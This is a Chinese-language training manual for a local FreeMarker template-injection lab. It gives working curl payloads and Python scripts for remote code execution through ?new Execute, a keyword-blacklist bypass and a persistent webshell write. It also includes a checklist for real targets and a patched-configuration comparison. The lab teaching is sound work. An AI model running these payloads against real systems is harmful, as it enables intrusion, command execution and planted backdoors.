# FreeMarker 模板注入练习手册

配套靶场：`~/代码库/靶场/freemarker-ssti/`（独立 compose，不并入根编排）

---

## 写在前面

FreeMarker 是 Apache 的 Java 模板引擎，Spring 项目里常用来渲染页面和邮件。
它的模板语言（FTL）不是纯文本替换——支持 `${...}` 插值、`<#...>` 指令、
内建函数（`?new`、`?api`、`?eval` 等）。当用户输入被拼进模板源码时，
这些能力就全暴露给攻击者，构成 SSTI（服务端模板注入）。

这个靶场跑的是**真正的 FreeMarker 2.3.32**，不是模拟引擎。三个 mode 的差异
只有两行配置（`newBuiltinClassResolver` 和 `?api` 开关），用来演示一个核心结论：
**危害上限由引擎能力面决定，不由过滤字符决定**。

这份手册要做完五件事：

- 把 `${7*7}` 到写落地 shell 之间的每一跳拆开，知道每一跳是谁做的
- 五关递进：探测 → 读文件 → RCE → 黑名单绕过 → 写 shell → 修复对照
- 给出**不用脚本的纯手工解法**（curl 逐条命令），先自己打，卡住了再看脚本
- 把 7 个脚本逐个拆开，看懂每一行在干什么（第 4 节）
- 打掉几个很常见的错误结论（第 5 节，附错误结论原文和实测反证）

**前置**：知道 HTTP query 参数是什么、能看懂一点 Python 字符串和 Java 代码即可。
不需要懂 FreeMarker 产品，也不需要懂 shell 重定向——第 2 节会讲清楚。

文中标注「源码」的是读代码得出的，标注「实测」的是在本机跑出来的，两者不混。
实测环境：macOS arm64 / Docker 29.7.2 / `eclipse-temurin:8-jdk` / FreeMarker 2.3.32，
2026-11-24。

---

## 0. 三分钟把环境跑起来

```bash
cd ~/代码库/靶场
./freemarker-ssti/up.sh
```

`up.sh` 做三件事：构建镜像 → 启动三个 JVM → 等端口就绪。
本机 buildx 默认会因为 `~/.docker/buildx` 不可写报 `operation not permitted`，
脚本已封装三级回退，不用手动配 `BUILDX_CONFIG`。

起来之后：

```
[+] 就绪：
   L1/L2/L4  vuln     http://127.0.0.1:19380/
   L3        filtered http://127.0.0.1:19381/
   L5        patched  http://127.0.0.1:19382/
```

三个端口是同一个容器里的三个 JVM（`app/start.sh`，源码），区别只在 mode：

- `19380` → `vuln`：`UNRESTRICTED_RESOLVER` + `?api` 开启，L1/L2/L4
- `19381` → `filtered`：同 vuln，但输入先过关键字黑名单，L3
- `19382` → `patched`：`ALLOWS_NOTHING_RESOLVER` + `?api` 关闭，L5

一键回归：

```bash
python3 freemarker-ssti/poc/verify.py
```

停：

```bash
docker compose -f freemarker-ssti/compose.yml down
```

> 19380 的 payload 是真能在容器里执行命令、往磁盘写文件的。所有端口只绑
> `127.0.0.1`，别改成 `0.0.0.0`，别放进多人可访问的网络。

---

## 1. 原理：五句话钉死

### 1.1 模板不是纯数据

很多人对模板注入的印象停留在 `${name}` 这种变量替换。但企业级模板引擎的
模板里嵌了一门**真正的编程语言**：条件判断、循环、函数调用、对象构造都有。
FreeMarker 的 FTL 就是这样，`${...}` 是插值表达式，`<#assign>` 是赋值指令，
`?new()` 是内建函数——它不是「占位符替换」，是「源码执行」。

靶场的模板在 `Main.java` 的 `render()` 里（源码），核心只有一行：

```java
String tpl = "Hello " + name + ", " + effective + "!";
```

`effective` 就是请求参数 `template` 的原样值。也就是说，**用户控制的是模板源码本身**。

### 1.2 漏洞点只有一行

`render()`（源码）：

```java
String effective = tplInput;
if ("filtered".equals(mode)) {
    effective = BLACKLIST.matcher(tplInput).replaceAll("");
}
String tpl = "Hello " + name + ", " + effective + "!";
Template template = new Template("dynamic", new StringReader(tpl), cfg);
template.process(data, out);
```

请求参数 `tplInput` 直接拼进模板字符串，然后 `new Template(...)` 解析它、
`process()` 执行它。于是 `?template=${7*7}` 拼出 `Hello guest, ${7*7}!`，
渲染成 `Hello guest, 49!`（实测）。整个靶场的入口就是这一处。

注意：**payload 不需要自己套模板外壳**——服务端已经把输入放在 FTL 源码位置了。
这和帆软靶场不同（帆软的 `${param}` 提供了外层大括号，payload 不能自己再套 `${}`）。

### 1.3 引擎能力面决定危害上限

确认模板会执行之后，下一个问题是：模板能给脚本什么能力？
`createConfig()`（源码）里注册了两个关键配置：

- `setNewBuiltinClassResolver(...)`：`?new` 能实例化哪些类
- `setAPIBuiltinEnabled(...)`：是否允许 `?api` 从对象反向拿 Java 类

`freemarker.template.utility.Execute` 是 FreeMarker 自带的一个类，实现了
`TemplateMethodModel` 接口——意思是「能当函数用」。当 resolver 允许实例化它时
（vuln 模式），一行 payload 就能 RCE：

```
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("cat /flag_l2")}
```

`?new()` 拿到 Execute 实例，`${ex(...)}` 像调用函数一样把参数交给它，
Execute 内部调用 `Runtime.getRuntime().exec(...)`（反编译源码，见 5.2）。

这就是 SSTI 严重性的来源：**注入点本身只是「能执行模板」，但引擎的能力面
把「能执行模板」变成了「能执行命令、能读写文件」**。如果引擎只支持四则运算，
同样的注入点危害就有限得多。

### 1.4 从注入到落地 shell

L2 的一次性 RCE 请求结束就没了。L4 演示怎么在磁盘留下可反复触发的后门：

- 用 `Execute` 执行 `sh -c`，把一段恶意 FTL 写到 `/app/webroot/shell.ftl`
- 访问 `/webroot/shell.ftl`，服务端 `renderShell()` 从磁盘读文件、当模板再渲染一次
- 落地文件里的 Execute 执行命令读 flag——等价于 JSP 容器执行 webshell

写文件这一步比想象中麻烦，因为 `Execute` 底层是 `Runtime.exec(String)`：
它按空白分词，不支持管道和重定向。靶场用的是经典技巧——把整条命令塞进一个
字符串，用 `${IFS%??}` 代替空格，配合 base64 编码避免引号嵌套。细节在第 2 节 L4
和第 5 节的踩坑记录里展开。

### 1.5 五句话总结

- 漏洞根因：用户可控数据被字符串拼进模板源码
- 严重性来源：`?new` 能实例化 Java 类、`?api` 能反射，能力面太宽
- 探测方法：`${7*7}` 看回显有没有 `49`
- 持久化手法：写落地 FTL 文件，让服务端再次渲染执行
- 修复方向：换 resolver / 关危险内建函数（砍能力），不是砍字符（黑名单）

---

## 2. 逐关实战（含纯手工解法）

这一节**只用 curl**，不碰任何 Python 脚本。每条命令都经过实测，可直接复制执行。
核心工具是 `curl -G --data-urlencode`：它自动做 URL 编码，
你不用手算 `%22`、`%24` 这些转义。

### L1 · 探测与读文件（19380）

先确认模板源码会被执行：

```bash
curl -sG 'http://127.0.0.1:19380/render' \
  --data-urlencode 'name=guest' \
  --data-urlencode 'template=${7*7}'
```

实测关键回显：

```
rendered=Hello guest, 49!
```

`49` 出现，说明 `${...}` 真被求值了。这一步纯算术，没有副作用。

然后用 `?new Execute` 读文件：

```bash
curl -sG 'http://127.0.0.1:19380/render' \
  --data-urlencode 'name=guest' \
  --data-urlencode 'template=<#assign ex="freemarker.template.utility.Execute"?new()>${ex("cat /flag_l1")}'
```

实测：

```
rendered=Hello guest, FLAG{fm_ssti_7x7_probe_2026}
```

**要点**：这一步已经在执行命令了——`cat` 就是一条命令。FreeMarker SSTI 里
「读文件」和「执行命令」是同一个原语，都是 Execute 的参数。

### L2 · ?new Execute RCE（19380）

把 `cat /flag_l1` 换成任意命令即可。先跑个 `id` 看权限：

```bash
curl -sG 'http://127.0.0.1:19380/render' \
  --data-urlencode 'name=guest' \
  --data-urlencode 'template=<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}'
```

实测：

```
rendered=Hello guest, uid=0(root) gid=0(root) groups=0(root)
```

再读 flag：

```bash
curl -sG 'http://127.0.0.1:19380/render' \
  --data-urlencode 'name=guest' \
  --data-urlencode 'template=<#assign ex="freemarker.template.utility.Execute"?new()>${ex("cat /flag_l2")}'
```

实测：`FLAG{fm_new_execute_rce_2026}`。

**要点**：Execute 实现 `TemplateMethodModel`，`?new()` 拿到实例后
`${ex("...")}` 就是函数调用。如果 resolver 不允许实例化它，这一关就不成立
（见 L5）。

### L3 · 绕过黑名单（19381）

`filtered` 模式在拼模板前会删掉这些连续字样（源码里的 `BLACKLIST`）：

```
Execute / Runtime / ProcessBuilder / freemarker.template.utility / java.lang / cat / /flag
```

朴素 payload 会被删成 `<#assign ex="."()>${ex(" _l3")}`，直接语法错（实测）。
绕过思路：FTL 是真正的语言，字符串能用 `+` 拼接。把类名和命令拆成
不含完整敏感词的片段，渲染时再拼回来：

```bash
curl -sG 'http://127.0.0.1:19381/render' \
  --data-urlencode 'name=guest' \
  --data-urlencode 'template=<#assign cn="freemarker" + ".template." + "utility." + "Exe" + "cute"><#assign ex=cn?new()>${ex("ca" + "t /fl" + "ag_l3")}'
```

对应关系：

- `freemarker.template.utility.Execute` → `"freemarker" + ".template." + "utility." + "Exe" + "cute"`
- `cat` → `"ca" + "t"`
- `/flag` → `"/fl" + "ag"`

实测：`FLAG{fm_blacklist_bypass_2026}`。

**要点**：过滤发生在字符串层，拼接发生在语义层。两者不在同一抽象层，
所以基于关键字的绕过是必然的，不是运气好。黑名单故意**没有删 `?new`**——
它是 FTL 语法，删了会让 payload 从语法层崩掉（`?new()` 变成 `()`），
反而练不到「拼接绕过」这个点（详见第 5 节错误 2）。

### L4 · 写落地 shell，持久化执行（19380）

这一步 payload 最长，先讲清楚命令怎么构造，再给可直接复制的版本。

**第一步：理解 `Runtime.exec(String)` 的限制**

Execute 内部把这行字符串交给 Java 的 `Runtime.exec(String)`（反编译源码，5.2）。
这个方法按**空白分词**，不支持管道 `|` 和重定向 `>`。所以不能写
`ex("echo x > /app/webroot/shell.ftl")`——`>` 会被当成一个普通参数。

解决办法是把整条命令塞进一个字符串，用 `sh -c` 包一层：
`sh -c 'echo BASE64 | base64 -d > /app/webroot/shell.ftl'`

**第二步：用 IFS 代替空格**

Java 分词只看空白字符。命令里只要出现真正的空格就会被拆开，所以空格要
用 shell 变量 `${IFS}` 代替——它在 `sh -c` 里展开成空格。但有个坑：

- `${IFS}` 默认是「空格 + tab + 换行」三个字符，`echo${IFS}xxx` 展开后 `echo`
  后面跟换行，`sh` 会报 `Syntax error: newline unexpected`（实测）
- `${IFS%??}` 去掉最后两个字符，只剩空格，才是安全的
- FTL 字符串里的 `${` 会被当插值先算掉，所以要写 `"$" + "{IFS%??}"` 拼出字面量

还有一个更隐蔽的坑（第 5 节错误 4 详述）：**`>` 后面绝对不能插 IFS**。
shell 解析重定向时不做变量展开后的重新分词，`>${IFS%??}/app/...` 会把展开的
空格当成文件名一部分，路径变成 `" /app/webroot/shell.ftl"`（带前导空格），
报 `cannot create ... Directory nonexistent`。正确写法是 `-d>/app/...` 直接接路径。

**第三步：实测命令**

先删掉可能残留的落地文件，保证结果不是假阳性：

```bash
rm -f ~/代码库/靶场/freemarker-ssti/app/webroot/shell.ftl
```

payload 要写进 `shell.ftl` 的内容是（读 flag_l4 的经典 payload）：

```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("cat /flag_l4")}
```

它的 base64 是：

```
PCNhc3NpZ24gZXg9ImZyZWVtYXJrZXIudGVtcGxhdGUudXRpbGl0eS5FeGVjdXRlIj9uZXcoKT4ke2V4KCJjYXQgL2ZsYWdfbDQiKX0=
```

由于 payload 里有引号，直接用 `--data-urlencode` 传字符串会踩 shell 引号嵌套的坑。
最稳的做法是先把 payload 写进一个**无换行**的临时文件，再用 `@file` 语法发送：

```bash
printf '%s' '<#assign ex="freemarker.template.utility.Execute"?new()><#assign c="sh -c echo" + "$" + "{IFS%??}" + "PCNhc3NpZ24gZXg9ImZyZWVtYXJrZXIudGVtcGxhdGUudXRpbGl0eS5FeGVjdXRlIj9uZXcoKT4ke2V4KCJjYXQgL2ZsYWdfbDQiKX0=|base64" + "$" + "{IFS%??}" + "-d>/app/webroot/shell.ftl">${ex(c)}' > /tmp/fm_l4.txt

curl -sG 'http://127.0.0.1:19380/render' \
  --data-urlencode 'name=guest' \
  --data-urlencode 'template@/tmp/fm_l4.txt'
```

注意 `printf '%s'` 而不是 `echo`——后者会在末尾加换行，`--data-urlencode @file`
会把换行一起编码进去，破坏 FTL 尾部语法（实测会静默失败）。

访问落地 shell：

```bash
curl -s 'http://127.0.0.1:19380/webroot/shell.ftl'
```

实测：

```
[shell rendered] FLAG{fm_persistent_ftl_shell_2026}
```

再访问一次，flag 仍在——这就是持久化的含义。

**要点**：L2 是一次性注入，请求结束就没了；L4 在磁盘上留下了可反复触发的
后门。请求参数过滤器管不到一个已经落地的文件被读取执行——这就是持久化
比一次性 RCE 更麻烦的原因。

### L5 · 修复对照（19382）

patched 模式从能力层删掉危险面：

- `newBuiltinClassResolver = ALLOWS_NOTHING_RESOLVER`：`?new` 实例化任何类都抛异常
- `setAPIBuiltinEnabled(false)`：关掉 `?api`，堵住反射路径

手工验证三件事：

```bash
# 1) 业务照常：算术仍算出 49
curl -sG 'http://127.0.0.1:19382/render' \
  --data-urlencode 'name=guest' --data-urlencode 'template=${7*7}'

# 2) ?new Execute 被挡
curl -sG 'http://127.0.0.1:19382/render' \
  --data-urlencode 'name=guest' \
  --data-urlencode 'template=<#assign ex="freemarker.template.utility.Execute"?new()>${ex("cat /flag_l2")}'

# 3) L3 的拼接绕过同样被挡
curl -sG 'http://127.0.0.1:19382/render' \
  --data-urlencode 'name=guest' \
  --data-urlencode 'template=<#assign cn="freemarker" + ".template." + "utility." + "Exe" + "cute"><#assign ex=cn?new()>${ex("id")}'
```

实测：

```
1) rendered=Hello guest, 49!
2) rendered=ERR:_MiscTemplateException: Instantiating ...Execute is not allowed...
3) rendered=ERR:_MiscTemplateException: Instantiating ...Execute is not allowed...
```

**要点**：修复关删的是能力，不是字符。L3 的拼接手法打到这里照样失效，
因为拦的是「能不能实例化那个类」，跟字符串长什么样无关。

---

## 3. 从手工到脚本

上面每条 curl 命令都能独立打靶，但用脚本有三个好处：

- **自动解析回显**：服务端返回的是多行文本，脚本用正则把 `rendered=` 后面的值抠出来，
  不用你肉眼从一屏 XML 里找 flag
- **自动找 flag**：`find_flag()` 用一条正则从回显里提 `FLAG{...}`
- **一键回归**：`verify.py` 把六关串起来跑，改完代码后一条命令确认全链路没坏

脚本全部只用 Python 标准库。`urllib` 发请求、`re` 解析回显、`subprocess` 起子进程，
没有 requests，换台机器也不会 `ModuleNotFoundError`。

先跑一遍建立整体印象：

```bash
python3 freemarker-ssti/poc/verify.py
```

---

## 4. 脚本逐个拆：从整体到一行

`poc/` 目录里一共 8 个文件，分三层：

- **底座** `_util.py`：封装修 HTTP、解析回显、拼 payload，其他脚本都 import 它
- **关卡脚本** `01` / `01b` / `02` ~ `05`：一关一个，每个都短，只干自己的事
- **总调度** `verify.py`：依次跑全部脚本，最后汇总

下面按「脚本整体干什么 → 拆到函数 → 拆到变量 → 单独讲一个语法点」的顺序来。
先记住一条主线：**所有关卡脚本的流程都是「拼 payload → 调 `render()` 发出去 →
拿 `rendered` 字段 → `find_flag()` 找 flag」**，差异只在 payload 是什么、打哪个端口。

### 4.1 `_util.py`：公共底座

这个文件不直接打靶，它是被其他 7 个文件 import 的工具箱。打开它先看最上面三个常量：

```python
VULN = "http://127.0.0.1:19380"
FILTERED = "http://127.0.0.1:19381"
PATCHED = "http://127.0.0.1:19382"
```

三个端口对应三种防护强度，脚本靠选哪个常量决定打哪一关。提成常量而不是
写死在每个脚本里，改端口时只改这一处。

接着是 `FLAG_RE = re.compile(r"FLAG\{[^}]*\}")`。这是全篇唯一用到的正则之一，
意思是「以 `FLAG{` 开头、中间是任意非 `}` 字符、以 `}` 结尾」。`[^}]` 里的 `^`
在方括号内表示取反，`*` 表示重复任意多次。

**函数逐个看：**

**`render(base, tpl, name="guest", timeout=20)`** —— 发一次模板渲染请求。

```python
url = base + "/render?" + urllib.parse.urlencode({"name": name, "template": tpl})
```

`urlencode` 把字典变成 `name=guest&template=xxx`，**并自动做 URL 编码**。
这一步很关键：payload 里有 `"`、`(`、`+`、`$` 这些字符，直接拼进 URL 会被
当成特殊符号（比如 `+` 会变成空格）。第 2 节手工打法里 `--data-urlencode`
替你做的事，就是这个函数在代码里做的事。

后面三层异常处理是标准套路：

```python
try:
    with urllib.request.urlopen(url, timeout=timeout) as r:
        body = r.read().decode("utf-8", "replace")
except urllib.error.HTTPError as e:      # 服务端返回 4xx/5xx
    body = e.read().decode("utf-8", "replace")
except OSError as e:                     # 连接不上、超时
    body = "ERR: %s" % e
```

分别处理「正常回显」「HTTP 报错但能读到 body」「根本连不上」三种情况。
这样即使靶场没起，脚本也只是返回一段 `ERR:` 文本，不会直接抛异常崩掉。

**语法点：`with` 语句。** `with ... as r:` 会在代码块结束后自动调用 `r.close()`
关闭连接，即使中间报错也会关。这是处理文件、网络连接时的标准写法。

**`parse(body)`** —— 把回显文本切成字典。

服务端返回的是这种格式：

```
label=vuln-19380
mode=vuln
name=guest
template=${7*7}
rendered=Hello guest, 49!
```

前四个字段一行一个，好取：

```python
for key in ("label", "mode", "name", "template"):
    m = re.search(r"^%s=([^\n]*)" % key, body, re.M)
    if m:
        fields[key] = m.group(1)
```

`re.M` 是多行模式，让 `^` 能匹配每一行的开头而不只是整段文本的开头。
`([^\n]*)` 是「抓到换行前的所有字符」，`m.group(1)` 取括号里抓到的那部分。

`rendered` 必须单独处理：

```python
i = body.find("\nrendered=")
if i >= 0:
    fields["rendered"] = body[i + len("\nrendered="):].rstrip("\n")
```

**语法点：切片 `[start:]`。** 意思是「从 `start` 一直取到字符串末尾」。
这里从 `\nrendered=` 后面开始，把后面所有行全收进来。帆软靶场早期版本只取了
`rendered=` 后第一行，结果 flag 在模板中间的单元格里全被截掉——这个坑提醒你：
**解析回显时先看清数据是单行还是多行**。

**`find_flag(text)`** 和 **`get(url)`** 都很直白：前者用正则提 flag，
后者做一次最简单的 GET，返回 `(状态码, 正文)` 二元组，只在 L4 访问落地 shell 时用。

**`exec_ftl(cmd_expr)`** —— 生成 RCE 的 payload 字符串。

```python
return ('<#assign ex="freemarker.template.utility.Execute"?new()>'
        '${ex(%s)}' % cmd_expr)
```

**语法点一：相邻字符串字面量自动拼接。** 两行带引号的字符串紧挨着写，Python
会自动连成一个。这样长 payload 可以按语义断行，不用写一堆 `+`。

**语法点二：`%` 格式化。** 字符串里的 `%s` 是占位符，最后的 `% cmd_expr` 把内容填进去。
做成函数的好处是：L1 读 flag_l1、L2 打 flag_l2、L5 测 patched，只改一行调用参数。

**`write_shell_ftl(content, path)`** —— L4 专用，生成写落地 shell 的 payload。
这是全靶场最复杂的函数，逐行拆：

```python
b64 = base64.b64encode(content.encode("utf-8")).decode("ascii")
```

把要写进去的 FTL 内容做 base64 编码。为什么？因为内容里有双引号，直接嵌进
shell 命令会引发多层引号转义，极容易写错；base64 只含字母数字和 `+/=`，安全。

```python
tag = '" + "$" + "{IFS%??}" + "'
cmd = ('"sh -c echo' + tag + b64 + '|base64' + tag + '-d>' + path + '"')
```

`tag` 是一段 FTL 字符串拼接的「胶水」。它的作用是让最终 FTL 运行时拼出字面量
`${IFS%??}`——直接写 `${IFS%??}` 的话，FreeMarker 会把它当插值先算掉，
根本传不到 shell。

**注意 `-d>` 后面直接接 `path`，没有 `tag`**。这是踩过坑后的正确写法：
重定向符后面插 IFS 会让空格变成文件名的一部分（第 5 节错误 4 详述）。

### 4.2 `01_probe.py`：最小闭环

整体就干一件事：发 `${7*7}`，看回显有没有 `49`。它是所有关卡脚本的模板，
结构最干净，先把这个看懂，后面几个都是往里换 payload。

```python
tpl = "${7*7}"
r = render(VULN, tpl)
print("  rendered: %s" % r["rendered"].strip())

if "49" not in r["rendered"]:
    print("[-] 没算出 49，${...} 没有被求值。")
    return 1
```

**语法点：`r["rendered"]`** —— 字典取键。`render()` 返回的是 `parse()` 构造的字典，
用方括号加键名取值。`.strip()` 去掉首尾空白，让打印出来的行整齐。

这里的判断逻辑很朴素：**只要回显里出现 `49` 就认为注入成立**。探测阶段不需要
精确解析，能证明 `${...}` 被求值就够了。

### 4.3 `01b_file_read.py`：换 payload，其余不动

和 `01_probe.py` 的结构几乎一样，只换了两处：

```python
tpl = exec_ftl('"cat /flag_l1"')
flag = find_flag(r["rendered"])
```

第一处把 payload 从算术换成 RCE（通过 `exec_ftl()` 生成），
第二处把「找 49」换成「找 flag」。**这就是脚本分层的价值**：
底座函数不变，关卡脚本只描述「这一关做什么」。

### 4.4 `02_rce.py`：命令由函数拼出来

```python
tpl = exec_ftl('"cat /flag_l2"')
```

和 01b 完全相同的链，只是目标换成 flag_l2。脚本里特意打印了完整 payload：

```python
print("  模板参数:")
print("    %s\n" % tpl)
```

这是教学脚本的自觉：把实际发出的 payload 打出来，你能拿它去第 2 节的手工
curl 里复现，两边对照着学。

### 4.5 `03_bypass.py`：多段字符串拼接 + 看过滤后的参数

```python
tpl = ('<#assign cn="freemarker" + ".template." + "utility." + "Exe" + "cute">'
       '<#assign ex=cn?new()>'
       '${ex("ca" + "t /fl" + "ag_l3")}')
```

这里没有调用 `exec_ftl()`，因为朴素 payload 会被黑名单删空——必须手工把类名
和命令拆成片段。每个片段都不含完整敏感词，但 FTL 运行时会把它们拼回来。

脚本还多打印了一行：

```python
print("  服务端收到的 template: %s" % r.get("template", ""))
```

**语法点：`dict.get(key, default)`**。和 `r["template"]` 不同，`get()` 在键不存在时
返回默认值而不是抛 `KeyError`。这里服务端一定会回显 `template` 字段，用哪种都行，
但 `get()` 更稳。打印它的目的是让你亲眼看到：**发给服务端的是什么样、
服务端过滤后剩什么**——这是理解黑名单绕过的直接证据。

### 4.6 `04_persist.py`：三步串联，还要检查中间结果

```python
shell_content = exec_ftl('"cat /flag_l4"')
write_tpl = write_shell_ftl(shell_content)
r1 = render(VULN, write_tpl)
if "ERR" in r1["rendered"]:
    print("        写文件失败: %s" % r1["rendered"][:200], file=sys.stderr)
    return 1
print("        写入完成（Execute 无 stdout，回显为空）")
```

这是唯一有「中间步骤检查」的脚本。为什么检查 `ERR`？因为 `Execute` 只回显 stdout，
写文件成功时 stdout 是空的（`rendered` 会是空的），失败时错误也常被吞掉——
所以这里只能做「有没有报错字样」的弱检查，真正的验证是第 3 步读落地文件。

```python
status, body = get(SHELL_URL)
flag = find_flag(body)
```

**语法点：元组解包。** `get()` 返回 `(状态码, 正文)` 二元组，
`status, body = ...` 一次性把两个值分别赋给两个变量。这是 Python 的常见写法。

**踩过的坑**：这个脚本曾经「假阳性」通过——因为手工 `docker exec` 往容器里
写过一个 `shell.ftl`，脚本第 2 步访问时读到了那个文件，看起来全过，实际上
payload 自己从没写成功过。后来修正了 `_util.py` 里 `>` 后面的 IFS 问题，
并且**先删掉落地文件再回归**，才确认是真的通了。教训：**验证前先清场**。

### 4.7 `05_patched.py`：把断言收进列表统一判定

这个脚本最长，但结构重复。核心是四次检查：

```python
ok = True
r = render(PATCHED, "${7*7}")
if "49" not in r["rendered"]:
    ok = False
...
if not ok:
    return 1
```

不写四个 `return 1`，而是用一个 `ok` 标志位收集所有结果，最后统一判定。
好处是**一次跑完能看全四项结果**，不会因为第一项失败就提前退出、看不到
后面三项是不是也坏了。调试修复关时这个特性很有用。

四次检查分别对应：业务不误伤、`?new` 被挡、拼接绕过被挡、`?api` 被关。

### 4.8 `verify.py`：总调度

```python
STEPS = [
    ("L1  插值探测", "01_probe.py"),
    ("L1  读文件", "01b_file_read.py"),
    ("L2  ?new Execute RCE", "02_rce.py"),
    ("L3  黑名单绕过", "03_bypass.py"),
    ("L4  落地 shell", "04_persist.py"),
    ("L5  修复对照", "05_patched.py"),
]
```

**语法点一：`Path(__file__).resolve().parent`**。`__file__` 是当前脚本路径，
`resolve()` 转成绝对路径，`parent` 取所在目录。这样无论你在哪个目录执行
`verify.py`，它都能找到同目录下的关卡脚本。

**语法点二：`subprocess.run(..., capture_output=True, text=True)`**。
起一个子进程跑关卡脚本，`capture_output=True` 把 stdout/stderr 抓下来，
`text=True` 让结果是字符串而不是字节。然后看 `p.returncode` 判断成功失败。

最后把失败的标签收进 `failed` 列表，一次性汇总——同样是「跑完全部再判定」的思路。

### 4.9 一图记住调用关系

```
verify.py
  ├─ 01_probe.py      → _util.render()
  ├─ 01b_file_read.py → _util.exec_ftl() → render() → find_flag()
  ├─ 02_rce.py        → 同上，换 flag 编号
  ├─ 03_bypass.py     → 手工拼 payload → render() → find_flag()
  ├─ 04_persist.py    → write_shell_ftl() → render() → get() → find_flag()
  └─ 05_patched.py    → exec_ftl() → render() ×4 → 汇总 ok
```

---

## 5. 认知纠错：四条错误推理链

这一节记录几条**真实的错误推理**，附原文和实测反证。看别人踩坑比看正确
答案更能建立直觉。

### 错误 1：「模板注入就是 SQL 注入，防住单引号就行」

**错误结论原文**：「模板注入本质是字符串拼接漏洞，跟 SQL 注入一样，
把输入里的引号转义掉就安全了。」

**实测反证**：`${7*7}` 里一个引号都没有，照样算出 `49`（实测）。
FTL 的插值语法 `${...}` 靠的是 `$` 和花括号，跟单引号无关。
L3 的绕过 payload 用了大量双引号，但转义引号并不能阻止 `"Exe" + "cute"`
这种拼接——因为 **`?new` 接受的是字符串表达式的值**，拼出来是什么就是什么。

**正确认知**：模板注入是「代码注入」，不是「数据注入」。用户输入成了源码，
防它要靠「不让源码执行危险操作」，不是靠过滤某几个字符。

### 错误 2：「加个黑名单，把 `?new` 删掉就安全了」

**错误结论原文**：「FreeMarker SSTI 都是靠 `?new`，把 `?new` 加进黑名单
过滤掉，payload 就从语法层失效了，肯定安全。」

**实测反证**：靶场最初的版本确实把 `\?new` 放进了黑名单，结果 L3 的 payload
变成 `<#assign ex="."()>${ex(" _l3")}`，报 `NonMethodException`——
**不是被安全拦截，而是语法崩了**。更关键的是：它同时把业务正常的
`?new` 用法也一并删掉了（如果业务模板里有合法的 `?new`，会一起坏）。
而且黑名单删 `?new` 只防住了这一种写法，`?api`、`?eval` 等路径仍在。

**正确认知**：`?new` 是 FTL 语法符号，删它等于「把语言的一部分阉掉」，
是粗暴且不全的防御。真正的修复是 L5 那样换 resolver——
`ALLOWS_NOTHING_RESOLVER` 让 `?new` 实例化任何类都抛异常，
业务里的 `${7*7}` 照常工作。**砍能力，不砍字符**。

### 错误 3：「禁用了 `?api`，攻击者就拿不到 Java 类了」

**错误结论原文**：「关掉 `api_builtin_enabled` 就堵死了反射路径，
模板里没法再碰 Java 对象了。」

**实测反证**：L2 的 RCE payload 根本没用 `?api`，只用 `?new`：

```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("cat /flag_l2")}
```

在只关 `?api`、但 resolver 仍是 `UNRESTRICTED_RESOLVER` 的服务上，这条照样执行
（实测拿到 flag）。`?api` 和 `?new` 是两条独立的路径，堵一条不等于堵另一条。

**正确认知**：FreeMarker 的 Java 暴露面有多个入口（`?new`、`?api`、
`ObjectWrapper` 的默认行为等）。修复时要逐个确认，L5 同时做了「换 resolver」
和「关 `?api`」两件事，缺一不可。

### 错误 4：「`>/app/webroot/shell.ftl` 和 `>${IFS%??}/app/...` 等价，都是空格分隔」

**错误结论原文**：「反正 `${IFS%??}` 展开就是空格，放在 `>` 后面跟直接写空格
效果一样，写文件肯定成功。」

**实测反证**：L4 早期的 payload 用 `-d>${IFS%??}/app/webroot/shell.ftl`，
回显是空的（看起来成功），但文件根本没落地。手动跑同一条命令看 stderr：

```
sh: 1: cannot create  /app/webroot/shell.ftl: Directory nonexistent
```

注意报错里的路径前有**两个空格**——展开的 IFS 空格被当成了文件名的一部分。
原因是 shell 在解析重定向时，变量名在重定向目标位置上不做「展开后重新分词」，
`${IFS%??}` 展开出的空格直接变成了路径的首字符。改成 `-d>/app/...`
（重定向后直接接路径）后立刻成功（实测拿到 flag）。

更隐蔽的是：这个 bug 曾经被一个**手工留下的落地文件**掩盖——脚本第 2 步
读到的是旧文件，看起来全过。删掉文件后重新回归才暴露真相。

**正确认知**：shell 分词在不同语法位置行为不同。IFS 技巧只适用于**参数位置**
（`echo${IFS}xxx`），不能用于重定向目标。而且**验证脚本前一定要清场**，
否则历史残留会制造假阳性。

---

## 6. 对照真实 FreeMarker 漏洞链

这个靶场为了能在本机跑、能把每一跳讲清楚，做了几处简化。逐项对照如下。

### 6.1 像的地方

- **引擎是真的**：跑 FreeMarker 2.3.32，`?new Execute` 链、resolver 配置都是真实的，
  不是用 Python 模拟的表达式求值
- **注入模型一致**：真实 SSTI 也是「用户输入进了模板源码」，靶场的字符串拼接
  精确复现了这一点
- **能力面决定危害**：真实环境里 `?new` 能实例化 Execute 就能 RCE，
  换成 `ALLOWS_NOTHING_RESOLVER` 就失效——靶场 L2 和 L5 的对照是真实的
- **持久化思路一致**：写落地文件 → 服务端再次渲染执行，等价于真实环境里
  写 JSP 到 webroot → 容器解析执行

### 6.2 简化的地方

- **入口方式**：真实漏洞里用户输入进模板的路径五花八门——模板文件名可控、
  `?eval` 参数、邮件模板内容、CMS 的模板编辑功能。靶场固定为 `/render` 的
  `template` 参数，便于聚焦原理
- **落地 shell 的格式**：真实环境写的是 `.jsp`/`.jspx`，由 Tomcat 执行；
  靶场写 `.ftl`，由 `renderShell()` 再次渲染执行。本质相同（文件落地 + 二次执行）
- **命令执行的回显**：Execute 只读 stdout、丢弃 stderr，真实攻击者常用
  DNS 外带或写入文件来读结果。靶场直接回显 stdout，便于教学
- **版本**：真实环境可能用更老的 FreeMarker（2.3.22 之前 `?new` 默认无限制）
  或更新版本（2.3.30+ 默认更严）。靶场用 2.3.32 但显式配置成宽松/严格两档，
  覆盖两种典型情况

### 6.3 迁移到真实环境的检查清单

打真实 FreeMarker 时，按这个顺序确认：

1. **输入是不是进了模板源码**：传 `${7*7}`，看回显有没有 `49`
2. **确认 FreeMarker 版本**：2.3.30+ 默认 `?new` 受限，但 `incompatibleImprovements`
   设置可能把它调回宽松模式
3. **试 `?new Execute`**：`<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`
4. **被拦就换路径**：`?api`（需 `api_builtin_enabled=true`）、`?eval`、
   `ObjectConstructor` 等
5. **有黑名单就拆字符串**：类名和命令用 `+` 拼接，参考 L3
6. **要持久化就找可写 + 可渲染的目录**：写上 `.ftl`/`.jsp`，访问触发

---

